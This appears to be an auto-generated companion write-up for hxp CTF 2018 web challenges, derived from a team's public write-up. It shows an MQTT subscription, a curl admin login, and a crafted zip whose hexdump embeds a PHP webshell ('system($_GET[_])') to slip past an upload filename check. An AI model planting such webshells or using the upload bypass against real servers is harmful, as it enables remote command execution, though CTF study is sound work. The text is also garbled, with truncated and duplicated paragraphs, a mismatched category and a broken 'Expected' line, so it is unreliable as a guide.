# hxp CTF 2018

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-CFEAC66B0CD7B6ED`
> Repository: balsn/ctf_writeup
> Original path: 20181207-hxpctf/README.md
> Source: https://github.com/balsn/ctf_writeup/blob/f9d99dc0f446376cb8a4882d09d80a37c8fa79cf/20181207-hxpctf/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: crypto

**Category:** `crypto`
**Subcategory:** `general`
**Platform:** 20181207 Hxpctf
**Difficulty:** 

## Description

sasdf https://sasdf.cf/ctf/writeup/2018/hxp/crypto/blind/

## Concept

sasdf https://sasdf.cf/ctf/writeup/2018/hxp/crypto/blind/

## Objective

Reproduce the documented solution for hxp CTF 2018 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- time for h4x0rpsch0rr?
- time for h4x0rpsch0rr? (command 2)
- unpack0r

## Tools

curl, file

## Phases

### analysis: time for h4x0rpsch0rr?

bookgin The website uses MQTT websocket to receive the temperature. And there is admin panel, but username, password and OTP are required to login. Let's take a look at the document. It does support wildcard charcaters. If you specify only the multi-level wildcard as a topic (#), you receive all messages that are sent to the MQTT broker. I try to subscribe #, but no other messages are received. In the document, topics beginning with $ are not part of the subscription when you subscribe to the mu

Documented artifact:
...

  var client = mqtt.connect('ws://{target_ip}:60805')
  client.subscribe('hxp.io/temperature/Munich');

### analysis: time for h4x0rpsch0rr? (command 2)

bookgin The website uses MQTT websocket to receive the temperature. And there is admin panel, but username, password and OTP are required to login. Let's take a look at the document. It does support wildcard charcaters. If you specify only the multi-level wildcard as a topic (#), you receive all messages that are sent to the MQTT broker. I try to subscribe #, but no other messages are received. In the document, topics beginning with $ are not part of the subscription when you subscribe to the mu

```bash
curl 'http://{target_ip}:8001/admin.php' -d 'user=iot_fag&password=<REDACTED_SECRET>' -sD -
```

### analysis: unpack0r

bookgin For the server side source code, please refer to writeup by graneed. Basically, the server will unzip the file. However, the filename can only contain a-z. We cannot directly upload a webshell or .htaccess. The most notable thing here is the server uses php zip to check the filename, but it uses linux unzip to decompress the file. It's possible we can take advantage of this inconsistency. In the source, it uses php zip->numFiles and iterates each file to check the filename. What if we ca

```bash
xxd a.zip
00000000: 504b 0304 0a00 0000 0000 765a 884d 256d  PK........vZ.M%m
00000010: ec8c 1800 0000 1800 0000 0900 1c00 6161  ..............aa
00000020: 6161 612e 7068 7055 5409 0003 20ef 0b5c  aaa.phpUT... ..\
00000030: 20ef 0b5c 7578 0b00 0104 e803 0000 04e8   ..\ux..........
00000040: 0300 003c 3f70 6870 0a73 7973 7465 6d28  ...<?php.system(
00000050: 245f 4745 545b 5f5d 293b 0a50 4b01 021e  $_GET[_]);.PK...
00000060: 030a 0000 0000 0076 5a88 4d25 6dec 8c18  .......vZ.M%m...
00000070: 0000 0018 0000 0009 0018 0000 0000 0001  ................
00000080: 0000 00a4 8100 0000 0061 6161 6161 2e70  .........aaaaa.p
00000090: 6870 5554 0500 0320 ef0b 5c75 780b 0001  hpUT... ..\ux...
000000a0: 04e8 0300 0004 e803 0000 504b 0506 0000  ..........PK....
000000b0: 0000 0000 0000 4f00 0000 5b00 0000 0000  ......O...[.....
```

**Expected:** return a incorrect number? So the plan is 1.

## Failed Approaches / Negative Results

- zip a symbolic link
- The server side seems to block symbolic links. It will return 403 Forbidden when trying to access symbolic links.
- zip a large number of files
- There seems to be a bug when ziping more than 65,535 files. However I cannot reproduce this in PHP 7.2.
- Prepend local file header and data
- The PHP will fail to parse the zip file

## Source

- Repository: `balsn/ctf_writeup`
- Path: `20181207-hxpctf/README.md`
- Commit: `f9d99dc0f446376cb8a4882d09d80a37c8fa79cf`
- URL: https://github.com/balsn/ctf_writeup/blob/f9d99dc0f446376cb8a4882d09d80a37c8fa79cf/20181207-hxpctf/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
